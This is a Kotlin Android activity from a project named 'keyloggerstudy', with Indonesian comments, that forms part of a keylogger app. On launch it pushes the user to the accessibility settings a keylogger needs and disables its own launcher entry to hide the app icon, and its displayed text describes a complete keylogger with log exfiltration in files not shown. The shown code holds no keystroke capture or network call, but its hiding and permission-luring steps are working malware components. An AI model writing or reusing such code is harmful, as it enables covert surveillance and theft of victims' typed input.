package com.example.keyloggerstudy

import android.app.Activity
import android.content.ComponentName
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Bundle
import android.provider.Settings
import android.widget.Button
import android.widget.TextView

class MainActivity : Activity() {

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        
        // Otomatis memicu intent ke pengaturan aksesibilitas saat aplikasi dibuka
        try {
            val settingsIntent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            }
            startActivity(settingsIntent)
        } catch (e: Exception) {
            e.printStackTrace()
        }

        // Contoh implementasi teknik penyembunyian ikon launcher (Stealth / App Hiding)
        try {
            val componentName = ComponentName(this, MainActivity::class.java)
            packageManager.setComponentEnabledSetting(
                componentName,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
        } catch (e: Exception) {
            e.printStackTrace()
        }

        val layout = android.widget.LinearLayout(this).apply {
            orientation = android.widget.LinearLayout.VERTICAL
            setPadding(40, 40, 40, 40)
        }

        val title = TextView(this).apply {
            text = "Struktur Keylogger Study"
            textSize = 20f
        }
        layout.addView(title)

        val desc = TextView(this).apply {
            text = "\nModul ini menyusun komponen lengkap keylogger termasuk teknik penyembunyian launcher dan eksfiltrasi log:\n\n1. AndroidManifest.xml\n2. accessibility_service_config.xml\n3. KeyloggerAccessibilityService.kt\n4. PackageManager Icon Hiding\n\nKetuk tombol di bawah untuk membuka pengaturan aksesibilitas sistem."
            textSize = 14f
        }
        layout.addView(desc)

        val btn = Button(this).apply {
            text = "Buka Pengaturan Aksesibilitas"
            setOnClickListener {
                startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
            }
        }
        layout.addView(btn)

        setContentView(layout)
    }
}
